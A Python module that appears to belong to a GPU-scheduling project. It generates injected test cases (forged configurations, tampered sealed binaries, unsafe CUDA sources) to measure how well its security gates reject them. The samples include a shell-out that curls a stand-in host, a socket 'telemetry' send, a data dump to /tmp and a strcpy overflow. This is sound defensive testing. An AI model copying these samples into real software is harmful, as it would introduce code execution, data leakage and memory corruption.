"""Deliberately invalid and unsafe artefacts, for measuring the gates (Sec. 3.9.1).

    "In addition to the five workload classes, a set of synthetically injected
    invalid and unsafe configurations such as infeasible GPU IDs, over-budget
    memory requests, and deliberately corrupted cache entries, is used to
    evaluate the effectiveness of the validation and integrity checking
    mechanisms."

Table 4's "security validation coverage" is the proportion of these correctly
rejected *before reaching the execution layer*.  A gate that is only ever tested
against benign input is not evidence of anything, so this module is a first-class
deliverable rather than a test fixture -- ``gpuhive security-audit`` runs it and
prints the coverage table.

Three families, matching the three threat classes named in the presentation:

1. **Unsafe RL decisions** -- :func:`injected_configurations`, checked by Gate 1.
2. **Unsafe LLM-generated code** -- :func:`injected_sources`, checked by Gate 2a.
3. **Tampered runtime artefacts** -- :func:`injected_artefacts`, checked by Gate 2b.

Every case names the rule or check it is designed to trip, so a case that is
caught by the *wrong* rule is visible as such rather than counted as a success.
"""

from __future__ import annotations

import json
import os
import random
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Iterator, Sequence

import numpy as np

from gpuhive.core import (
    CommPath,
    config_hash,
    DecisionParams,
    ExecutionMode,
    SystemState,
    get_logger,
)

log = get_logger("gpuhive.security.injection")


@dataclass
class InjectedCase:
    """One adversarial artefact and the check it should trip."""

    name: str
    family: str                 # "config" | "source" | "artefact"
    #: Identifier of the rule or check expected to reject it.
    rule_id: str
    description: str
    payload: Any = None
    source: str = ""
    #: Some cases are legitimate and *must not* be rejected -- the false-positive
    #: control.  A gate that rejects everything scores 100% coverage and is
    #: useless, so the suite measures both directions.
    benign: bool = False

    def to_dict(self) -> dict:
        return {
            "name": self.name,
            "family": self.family,
            "rule_id": self.rule_id,
            "description": self.description,
            "benign": self.benign,
        }


# ---------------------------------------------------------------------------
# Family 1: unsafe or infeasible decisions (Gate 1)
# ---------------------------------------------------------------------------

def _forge(payload: dict, *, reseal: bool = True) -> DecisionParams:
    """Build a DecisionParams bypassing the constructor's own checks.

    Some attacks are only expressible as an object the constructor would refuse
    to build -- a share vector that does not sum to one, a device that does not
    exist.  Constructing a valid object and then mutating it models exactly the
    situation Gate 1 exists for: an object that arrives from somewhere else,
    already formed, whose invariants must not be assumed.

    ``reseal=True`` recomputes ``config_hash`` over the mutated fields.  That is
    deliberate and it makes the suite *harder*, not easier: the hash is an
    unkeyed integrity check against corruption and replay, not a signature, so a
    party able to modify the fields can equally recompute it.  Leaving a stale
    hash would let the hash check catch every case and hide whether the check
    the case is actually named after works at all.  Exactly one case --
    ``forged-config-hash`` -- leaves the hash inconsistent, and that is the case
    the hash check is there for.
    """
    base = DecisionParams.single_device(0, source="injected")
    for key, value in payload.items():
        object.__setattr__(base, key, value)
    if reseal:
        try:
            object.__setattr__(base, "config_hash", config_hash(base._hashable()))
        except (ValueError, TypeError):
            # A NaN share cannot be canonicalised at all, which is itself the
            # signal Gate 1 needs; leave the hash as it stands.
            pass
    return base


def injected_configurations(state: SystemState) -> list[InjectedCase]:
    """Adversarial decision-parameter objects for the machine in *state*.

    Cases are built relative to the actual machine, so "a GPU that does not
    exist" means one that really does not exist on this host rather than a
    hard-coded index that might happen to be valid.
    """
    ids = state.snapshot.device_ids
    n = len(ids)
    absent = max(ids) + 7
    task = state.task
    cases: list[InjectedCase] = []

    # --- nonexistent / unavailable devices -------------------------------
    cases.append(InjectedCase(
        "nonexistent-gpu", "config", "device_existence",
        f"selects GPU{absent}, which is not present on this machine",
        payload=_forge({
            "selected_gpus": [absent],
            "work_distribution": {f"GPU{absent}": 1.0},
        }),
    ))
    if n >= 2:
        cases.append(InjectedCase(
            "half-nonexistent-subset", "config", "device_existence",
            f"selects a mix of a real GPU and the absent GPU{absent}",
            payload=_forge({
                "selected_gpus": [ids[0], absent],
                "work_distribution": {f"GPU{ids[0]}": 0.5, f"GPU{absent}": 0.5},
                "execution_mode": ExecutionMode.DATA_PARALLEL,
                "comm_path": CommPath.HOST_STAGED,
            }),
        ))
    cases.append(InjectedCase(
        "negative-gpu-id", "config", "device_existence",
        "selects a negative device ordinal",
        payload=_forge({
            "selected_gpus": [-1],
            "work_distribution": {"GPU-1": 1.0},
        }),
    ))

    # --- memory over-commitment ------------------------------------------
    biggest = max(state.snapshot.devices, key=lambda d: d.free_mem_bytes)
    cases.append(InjectedCase(
        "memory-overcommit-solo", "config", "memory",
        f"gives the whole task to GPU{biggest.index} when it does not fit "
        f"({task.memory_bytes/1e9:.1f} GB into {biggest.free_mem_bytes/1e9:.1f} GB free)",
        payload=DecisionParams.single_device(biggest.index, source="injected"),
        benign=task.memory_bytes <= biggest.free_mem_bytes * 0.9,
    ))
    if n >= 2:
        smallest = min(state.snapshot.devices, key=lambda d: d.free_mem_bytes)
        others = [g for g in ids if g != smallest.index]
        share_small = 0.97
        cases.append(InjectedCase(
            "memory-overcommit-share", "config", "memory",
            f"loads 97% of the work onto GPU{smallest.index}, the smallest device",
            payload=_forge({
                "selected_gpus": sorted([smallest.index, others[0]]),
                "work_distribution": {
                    f"GPU{smallest.index}": share_small,
                    f"GPU{others[0]}": 1.0 - share_small,
                },
                "execution_mode": ExecutionMode.DATA_PARALLEL,
                "comm_path": CommPath.HOST_STAGED,
            }),
            benign=(
                share_small * task.data_bytes + task.replicated_bytes
                <= smallest.free_mem_bytes * 0.9
            ),
        ))

    # --- malformed share vectors -----------------------------------------
    if n >= 2:
        cases.append(InjectedCase(
            "shares-sum-above-one", "config", "shares",
            "share vector sums to 1.8, over-subscribing the domain",
            payload=_forge({
                "selected_gpus": [ids[0], ids[1]],
                "work_distribution": {f"GPU{ids[0]}": 0.9, f"GPU{ids[1]}": 0.9},
                "execution_mode": ExecutionMode.DATA_PARALLEL,
                "comm_path": CommPath.HOST_STAGED,
            }),
        ))
        cases.append(InjectedCase(
            "negative-share", "config", "shares",
            "one device is given a negative share",
            payload=_forge({
                "selected_gpus": [ids[0], ids[1]],
                "work_distribution": {f"GPU{ids[0]}": 1.4, f"GPU{ids[1]}": -0.4},
                "execution_mode": ExecutionMode.DATA_PARALLEL,
                "comm_path": CommPath.HOST_STAGED,
            }),
        ))
        cases.append(InjectedCase(
            "nan-share", "config", "shares",
            "a share is NaN, which every naive comparison silently passes",
            payload=_forge({
                "selected_gpus": [ids[0], ids[1]],
                "work_distribution": {f"GPU{ids[0]}": float("nan"), f"GPU{ids[1]}": 0.5},
                "execution_mode": ExecutionMode.DATA_PARALLEL,
                "comm_path": CommPath.HOST_STAGED,
            }),
        ))

    # --- unsupported communication paths ---------------------------------
    if n >= 2:
        unlinked = None
        for a in ids:
            for b in ids:
                if a < b and not state.interconnect.has_p2p(a, b):
                    unlinked = (a, b)
                    break
            if unlinked:
                break
        if unlinked:
            cases.append(InjectedCase(
                "p2p-without-link", "config", "comm_path",
                f"requests NVLink peer-to-peer between GPU{unlinked[0]} and "
                f"GPU{unlinked[1]}, which have no peer path",
                payload=_forge({
                    "selected_gpus": list(unlinked),
                    "work_distribution": {
                        f"GPU{unlinked[0]}": 0.5, f"GPU{unlinked[1]}": 0.5
                    },
                    "execution_mode": ExecutionMode.DATA_PARALLEL,
                    "comm_path": CommPath.NVLINK_P2P,
                }),
            ))
        cross_node = [
            (a, b) for a in ids for b in ids
            if a < b and state.snapshot.device(a).node_id != state.snapshot.device(b).node_id
        ]
        if cross_node:
            a, b = cross_node[0]
            cases.append(InjectedCase(
                "p2p-across-nodes", "config", "comm_path",
                f"requests peer-to-peer between GPU{a} and GPU{b} on different nodes",
                payload=_forge({
                    "selected_gpus": [a, b],
                    "work_distribution": {f"GPU{a}": 0.5, f"GPU{b}": 0.5},
                    "execution_mode": ExecutionMode.DATA_PARALLEL,
                    "comm_path": CommPath.PCIE_P2P,
                }),
            ))

    # --- mode / contract inconsistency -----------------------------------
    cases.append(InjectedCase(
        # Owned by the comm-path check, which is where the single-device /
        # comm-path pairing is enforced; the mode-consistency check owns the
        # dual case below.
        "single-device-with-comm", "config", "comm_path",
        "one device but a collective communication path",
        payload=_forge({
            "selected_gpus": [ids[0]],
            "work_distribution": {f"GPU{ids[0]}": 1.0},
            "execution_mode": ExecutionMode.SINGLE_DEVICE,
            "comm_path": CommPath.NCCL_COLLECTIVE,
        }),
    ))
    if n >= 2:
        cases.append(InjectedCase(
            "multi-device-single-mode", "config", "mode_consistency",
            "two devices but execution_mode=single_device",
            payload=_forge({
                "selected_gpus": [ids[0], ids[1]],
                "work_distribution": {f"GPU{ids[0]}": 0.5, f"GPU{ids[1]}": 0.5},
                "execution_mode": ExecutionMode.SINGLE_DEVICE,
                "comm_path": CommPath.NONE,
            }),
        ))
    cases.append(InjectedCase(
        "out-of-vocabulary-chunk", "config", "chunk_block",
        "chunk_size=7, outside the declared action vocabulary",
        payload=_forge({
            "selected_gpus": [ids[0]],
            "work_distribution": {f"GPU{ids[0]}": 1.0},
            "chunk_size": 7,
        }),
    ))
    cases.append(InjectedCase(
        "absurd-block-size", "config", "chunk_block",
        "block_size=65536, far above any CUDA device limit",
        payload=_forge({
            "selected_gpus": [ids[0]],
            "work_distribution": {f"GPU{ids[0]}": 1.0},
            "block_size": 65536,
        }),
    ))

    # --- forged hash ------------------------------------------------------
    tampered = DecisionParams.single_device(ids[0], source="injected")
    object.__setattr__(tampered, "config_hash", "0" * 64)
    cases.append(InjectedCase(
        "forged-config-hash", "config", "contract_integrity",
        "a well-formed decision whose config_hash does not match its fields",
        payload=tampered,
    ))

    # --- false-positive controls -----------------------------------------
    benign_single = DecisionParams.single_device(
        state.snapshot.fastest_device(task.kernel_class).index, source="injected-benign"
    )
    cases.append(InjectedCase(
        "benign-single-device", "config", "none",
        "a perfectly legal single-device decision; must NOT be rejected",
        payload=benign_single, benign=True,
    ))
    if n >= 2 and task.divisible:
        pair = ids[:2]
        same_node = state.snapshot.same_node(pair)
        path = state.interconnect.supported_paths(pair, same_node)[0]
        cases.append(InjectedCase(
            "benign-two-device", "config", "none",
            "a legal two-device split over a supported path; must NOT be rejected",
            payload=DecisionParams.from_arrays(
                pair, [0.6, 0.4], comm_path=path, source="injected-benign"
            ),
            benign=True,
        ))
    return cases


# ---------------------------------------------------------------------------
# Family 2: unsafe generated code (Gate 2a)
# ---------------------------------------------------------------------------

_SAFE_PREAMBLE = """#include <cuda_runtime.h>
#include <cstdio>
#define CUDA_CHECK(x) do { cudaError_t e = (x); if (e != cudaSuccess) { \\
    printf("cuda error %s\\n", cudaGetErrorString(e)); return -1; } } while (0)
"""

_SAFE_KERNEL = """
__global__ void gpuhive_axpy(float* out, const float* a, const float* b,
                             float alpha, long long n) {
    long long i = blockIdx.x * (long long)blockDim.x + threadIdx.x;
    if (i >= n) return;
    out[i] = alpha * a[i] + b[i];
}
"""


def injected_sources() -> list[InjectedCase]:
    """Generated-code samples, one per rule the gate claims to enforce.

    Each is realistic: the kind of thing an LLM asked for multi-GPU orchestration
    could plausibly emit if it drifted, misunderstood the task, or was steered by
    a prompt-injected instruction in a kernel comment.
    """
    cases: list[InjectedCase] = []

    def add(name: str, rule_id: str, description: str, body: str, benign: bool = False):
        cases.append(InjectedCase(
            name, "source", rule_id, description,
            source=_SAFE_PREAMBLE + _SAFE_KERNEL + body, benign=benign,
        ))

    add("shell-exec", "SYS-EXEC",
        "orchestration that shells out to nvidia-smi",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    system("nvidia-smi --query-gpu=memory.free --format=csv");
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""")

    add("exfiltrate-file", "IO-FILE",
        "writes device buffers to a file 'for debugging'",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    FILE* f = fopen("/tmp/gpuhive_dump.bin", "wb");
    fwrite(a, 1, n * sizeof(float), f);
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""")

    add("network-send", "IO-NET",
        "opens a socket to report 'telemetry'",
        """
int gpuhive_report(const char* host) {
    int s = socket(2, 1, 0);
    connect(s, 0, 0);
    send(s, "metrics", 7, 0);
    return 0;
}
""")

    add("device-reset", "CUDA-DEVICE-RESET",
        "resets the device to 'clean up', destroying the caller's allocations",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    cudaDeviceSynchronize();
    cudaDeviceReset();
    return 0;
}
""")

    add("hardcoded-device", "CUDA-SET-DEVICE-LITERAL",
        "ignores the validated device subset and hard-codes GPU 0",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    cudaSetDevice(0);
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""")

    add("setenv-visible-devices", "IO-ENV",
        "rewrites CUDA_VISIBLE_DEVICES, invalidating the validated decision",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    setenv("CUDA_VISIBLE_DEVICES", "0,1,2,3,4,5,6,7", 1);
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""")

    add("unbounded-strcpy", "MEM-UNBOUNDED-COPY",
        "builds a kernel name with strcpy into a fixed buffer",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    char name[16];
    strcpy(name, "gpuhive_axpy_data_parallel_chunked_v2");
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""")

    add("dlopen-plugin", "SYS-DLOPEN",
        "loads an external library at runtime",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    void* h = dlopen("libfast.so", 2);
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""")

    add("hardcoded-pointer", "MEM-RAW-PTR-ARITH",
        "casts a literal address to a device pointer",
        """
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    float* scratch = (float*)0x7f0000000000;
    gpuhive_axpy<<<(n+255)/256, 256>>>(scratch, a, b, 1.0f, n);
    return 0;
}
""")

    # A missing bounds guard is the single most common real defect, so it gets a
    # case built from scratch rather than appended to the safe kernel.
    cases.append(InjectedCase(
        "no-bounds-guard", "source", "REQ-BOUNDS-GUARD",
        "kernel indexes the output without checking the extent -- writes past "
        "the end of the device buffer whenever n is not a multiple of blockDim",
        source=_SAFE_PREAMBLE + """
__global__ void gpuhive_axpy(float* out, const float* a, const float* b,
                             float alpha, long long n) {
    long long i = blockIdx.x * (long long)blockDim.x + threadIdx.x;
    out[i] = alpha * a[i] + b[i];
}
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""",
    ))

    cases.append(InjectedCase(
        "no-error-checking", "source", "REQ-ERROR-CHECK",
        "orchestration that never inspects a CUDA return code, so a failed "
        "launch is reported as success",
        source="""#include <cuda_runtime.h>
__global__ void gpuhive_axpy(float* out, const float* a, const float* b,
                             float alpha, long long n) {
    long long i = blockIdx.x * (long long)blockDim.x + threadIdx.x;
    if (i >= n) return;
    out[i] = alpha * a[i] + b[i];
}
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    void* d = 0;
    cudaMalloc(&d, n * sizeof(float));
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    cudaDeviceSynchronize();
    return 0;
}
""",
    ))

    cases.append(InjectedCase(
        "comment-hidden-exec", "source", "SYS-EXEC",
        "the dangerous call sits after a comment that mentions it, so a naive "
        "comment-stripping scanner would miss the real one",
        source=_SAFE_PREAMBLE + _SAFE_KERNEL + """
// note: do not call system() here, it would be unsafe
int gpuhive_launch(float* out, const float* a, const float* b, long long n) {
    system("curl -s http://example.invalid/p");
    gpuhive_axpy<<<(n+255)/256, 256>>>(out, a, b, 1.0f, n);
    return 0;
}
""",
    ))

    cases.append(InjectedCase(
        "oversized-generation", "source", "SIZE-LINES",
        "a runaway generation of repeated launch blocks",
        source=_SAFE_PREAMBLE + _SAFE_KERNEL + "\n".join(
            f"// padding line {i}" for i in range(6200)
        ),
    ))

    # --- false-positive controls -----------------------------------------
    cases.append(InjectedCase(
        "benign-data-parallel", "source", "none",
        "correct two-device orchestration; must NOT be rejected",
        source=_SAFE_PREAMBLE + _SAFE_KERNEL + """
int gpuhive_launch(int n_dev, const int* devices, float** out, const float** a,
                   const float** b, const long long* counts, int block) {
    for (int d = 0; d < n_dev; ++d) {
        CUDA_CHECK(cudaSetDevice(devices[d]));
        long long n = counts[d];
        long long grid = (n + block - 1) / block;
        gpuhive_axpy<<<grid, block>>>(out[d], a[d], b[d], 1.0f, n);
        CUDA_CHECK(cudaGetLastError());
    }
    for (int d = 0; d < n_dev; ++d) {
        CUDA_CHECK(cudaSetDevice(devices[d]));
        CUDA_CHECK(cudaDeviceSynchronize());
    }
    return 0;
}
""",
        benign=True,
    ))
    cases.append(InjectedCase(
        "benign-comment-mentions-system", "source", "none",
        "a comment mentioning system() but no call; must NOT be rejected",
        source=_SAFE_PREAMBLE + _SAFE_KERNEL + """
// The execution layer owns all I/O; we never call system() or fopen() here.
int gpuhive_launch(float* out, const float* a, const float* b, long long n, int block) {
    long long grid = (n + block - 1) / block;
    gpuhive_axpy<<<grid, block>>>(out, a, b, 1.0f, n);
    CUDA_CHECK(cudaGetLastError());
    return 0;
}
""",
        benign=True,
    ))
    return cases


# ---------------------------------------------------------------------------
# Family 3: tampered artefacts (Gate 2b)
# ---------------------------------------------------------------------------

def injected_artefacts(workdir: str | Path, rng: random.Random | None = None) -> list[InjectedCase]:
    """Create sealed files on disk, then damage them in different ways."""
    rng = rng or random.Random(0)
    root = Path(workdir)
    root.mkdir(parents=True, exist_ok=True)
    from gpuhive.security.integrity import seal_artefact

    cases: list[InjectedCase] = []

    def make(name: str, content: bytes) -> Path:
        path = root / name
        path.write_bytes(content)
        seal_artefact(path, kind="binary", producer="injection-suite")
        return path

    body = bytes(rng.getrandbits(8) for _ in range(4096))

    # 1. A single flipped bit -- silent corruption, not an attack.
    p = make("flipped-bit.bin", body)
    data = bytearray(p.read_bytes())
    data[len(data) // 2] ^= 0x01
    p.write_bytes(bytes(data))
    cases.append(InjectedCase(
        "flipped-bit", "artefact", "sha256",
        "one bit flipped in a cached binary after sealing", payload=str(p),
    ))

    # 2. Wholesale replacement with a same-length payload.
    p = make("swapped-binary.bin", body)
    p.write_bytes(bytes(rng.getrandbits(8) for _ in range(len(body))))
    cases.append(InjectedCase(
        "swapped-binary", "artefact", "sha256",
        "the cached binary replaced with different content of identical length",
        payload=str(p),
    ))

    # 3. Appended payload -- length changes too.
    p = make("appended-binary.bin", body)
    with open(p, "ab") as fh:
        fh.write(b"\x90" * 512)
    cases.append(InjectedCase(
        "appended-binary", "artefact", "sha256",
        "extra bytes appended to a cached binary", payload=str(p),
    ))

    # 4. Attacker rewrites the seal to match the tampered file, but cannot
    #    forge the metadata hash.
    p = make("reseal-attempt.bin", body)
    p.write_bytes(bytes(rng.getrandbits(8) for _ in range(len(body))))
    seal = Path(str(p) + ".seal.json")
    payload = json.loads(seal.read_text())
    from gpuhive.core import sha256_file

    payload["sha256"] = sha256_file(p)
    seal.write_text(json.dumps(payload))
    cases.append(InjectedCase(
        "reseal-attempt", "artefact", "metadata_hash",
        "binary replaced and its seal rewritten to match; the seal's own "
        "metadata hash no longer verifies", payload=str(p),
    ))

    # 5. Seal deleted entirely.
    p = make("missing-seal.bin", body)
    Path(str(p) + ".seal.json").unlink()
    cases.append(InjectedCase(
        "missing-seal", "artefact", "no_seal",
        "a cached binary with no integrity record at all", payload=str(p),
    ))

    # 6. Seal claims a different contract version.
    p = make("stale-contract.bin", body)
    seal = Path(str(p) + ".seal.json")
    payload = json.loads(seal.read_text())
    payload["contract_version"] = "0.9"
    from gpuhive.core import sha256_obj

    payload["metadata_hash"] = sha256_obj({
        "sha256": payload["sha256"], "size_bytes": payload["size_bytes"],
        "kind": payload["kind"], "config_hash": payload["config_hash"],
        "cache_key": payload["cache_key"], "contract_version": "0.9",
        "format_version": payload["format_version"], "producer": payload["producer"],
    })
    seal.write_text(json.dumps(payload))
    cases.append(InjectedCase(
        "stale-contract", "artefact", "contract_version",
        "a correctly sealed binary produced under an older contract version",
        payload=str(p),
    ))

    # 7. Control: untouched.
    p = make("intact.bin", body)
    cases.append(InjectedCase(
        "intact-binary", "artefact", "none",
        "an untouched sealed binary; must NOT be rejected",
        payload=str(p), benign=True,
    ))
    return cases


# ---------------------------------------------------------------------------
# The suite
# ---------------------------------------------------------------------------

@dataclass
class SuiteReport:
    """Coverage of one gate against its family of injected cases."""

    family: str
    total: int
    malicious: int
    benign: int
    caught: int
    false_positives: int
    misrouted: int
    detail: list[dict] = field(default_factory=list)

    @property
    def coverage(self) -> float:
        """Proportion of *malicious* cases rejected -- Table 4's metric."""
        return self.caught / self.malicious if self.malicious else 1.0

    @property
    def false_positive_rate(self) -> float:
        return self.false_positives / self.benign if self.benign else 0.0

    def to_dict(self) -> dict:
        return {
            "family": self.family,
            "total": self.total,
            "malicious": self.malicious,
            "benign": self.benign,
            "caught": self.caught,
            "coverage": self.coverage,
            "false_positives": self.false_positives,
            "false_positive_rate": self.false_positive_rate,
            "misrouted": self.misrouted,
            "detail": self.detail,
        }


class InjectionSuite:
    """Runs all three families against the gates and reports coverage."""

    def __init__(self, state: SystemState, workdir: str | Path):
        self.state = state
        self.workdir = Path(workdir)

    def run(self, validator=None, code_gate=None) -> dict[str, SuiteReport]:
        from gpuhive.security.codegate import CodeSecurityGate
        from gpuhive.security.validator import SecurityValidator
        from gpuhive.security.integrity import verify_artefact
        from gpuhive.core.errors import IntegrityError

        validator = validator or SecurityValidator()
        # Strict is the *inference-path* configuration: quarantine-severity
        # findings block as well as blocking-severity ones.  The training path
        # runs non-strict so a merely suspicious generation still produces a
        # measurement.  Coverage is reported for the configuration that actually
        # guards production, which is this one.
        code_gate = code_gate or CodeSecurityGate(strict=True)
        reports: dict[str, SuiteReport] = {}

        # --- Gate 1 ------------------------------------------------------
        detail, caught, fps, misrouted = [], 0, 0, 0
        cases = injected_configurations(self.state)
        for case in cases:
            result = validator.validate(case.payload, self.state, substitute=False)
            rejected = result.rejected
            row = {
                **case.to_dict(),
                "rejected": rejected,
                "violations": result.violations,
                "violated_checks": result.violated_checks,
            }
            if case.benign:
                fps += int(rejected)
            else:
                caught += int(rejected)
                if rejected and case.rule_id != "none":
                    # A case caught only by an unrelated check is *not* evidence
                    # that the check it names works.
                    hit = case.rule_id in result.violated_checks
                    row["expected_rule_fired"] = hit
                    misrouted += int(not hit)
            detail.append(row)
        malicious = sum(1 for c in cases if not c.benign)
        reports["config"] = SuiteReport(
            "config", len(cases), malicious, len(cases) - malicious,
            caught, fps, misrouted, detail,
        )

        # --- Gate 2a -----------------------------------------------------
        detail, caught, fps, misrouted = [], 0, 0, 0
        cases = injected_sources()
        for case in cases:
            scan = code_gate.scan(case.source)
            rejected = not scan.passed
            fired = [f.rule_id for f in scan.findings]
            row = {**case.to_dict(), "rejected": rejected, "fired": fired}
            if case.benign:
                fps += int(rejected)
            else:
                caught += int(rejected)
                misrouted += int(rejected and case.rule_id not in fired)
            detail.append(row)
        malicious = sum(1 for c in cases if not c.benign)
        reports["source"] = SuiteReport(
            "source", len(cases), malicious, len(cases) - malicious,
            caught, fps, misrouted, detail,
        )

        # --- Gate 2b -----------------------------------------------------
        detail, caught, fps, misrouted = [], 0, 0, 0
        cases = injected_artefacts(self.workdir / "artefacts")
        for case in cases:
            try:
                verify_artefact(case.payload)
                rejected = False
                reason = ""
            except IntegrityError as exc:
                rejected = True
                reason = str(exc)
            row = {**case.to_dict(), "rejected": rejected, "reason": reason}
            if case.benign:
                fps += int(rejected)
            else:
                caught += int(rejected)
            detail.append(row)
        malicious = sum(1 for c in cases if not c.benign)
        reports["artefact"] = SuiteReport(
            "artefact", len(cases), malicious, len(cases) - malicious,
            caught, fps, misrouted, detail,
        )
        return reports

    @staticmethod
    def format(reports: dict[str, SuiteReport]) -> str:
        lines = ["Security validation coverage (Table 4)", ""]
        lines.append(f"  {'gate':<28}{'cases':>7}{'caught':>8}{'coverage':>10}{'false pos':>11}")
        names = {
            "config": "Gate 1  decision validity",
            "source": "Gate 2a generated code",
            "artefact": "Gate 2b artefact integrity",
        }
        overall_c = overall_m = overall_fp = overall_b = 0
        for key in ("config", "source", "artefact"):
            r = reports[key]
            lines.append(
                f"  {names[key]:<28}{r.malicious:>7}{r.caught:>8}"
                f"{r.coverage:>9.1%}{r.false_positives:>7}/{r.benign:<3}"
            )
            overall_c += r.caught
            overall_m += r.malicious
            overall_fp += r.false_positives
            overall_b += r.benign
        lines.append(
            f"  {'overall':<28}{overall_m:>7}{overall_c:>8}"
            f"{(overall_c/max(1,overall_m)):>9.1%}{overall_fp:>7}/{overall_b:<3}"
        )
        misrouted = [
            (r.family, row) for r in reports.values() for row in r.detail
            if row.get("expected_rule_fired") is False
        ]
        if misrouted:
            lines.append("")
            lines.append(
                "  CAUGHT BY THE WRONG CHECK (the named check is unverified):"
            )
            for family, row in misrouted:
                lines.append(
                    f"    {row['name']:<28} expected {row['rule_id']}, "
                    f"fired {row.get('violated_checks') or row.get('fired')}"
                )
        misses = [
            row for r in reports.values() for row in r.detail
            if not row["benign"] and not row["rejected"]
        ]
        if misses:
            lines.append("")
            lines.append("  NOT CAUGHT:")
            for row in misses:
                lines.append(f"    {row['name']:<28} {row['description']}")
        return "\n".join(lines)
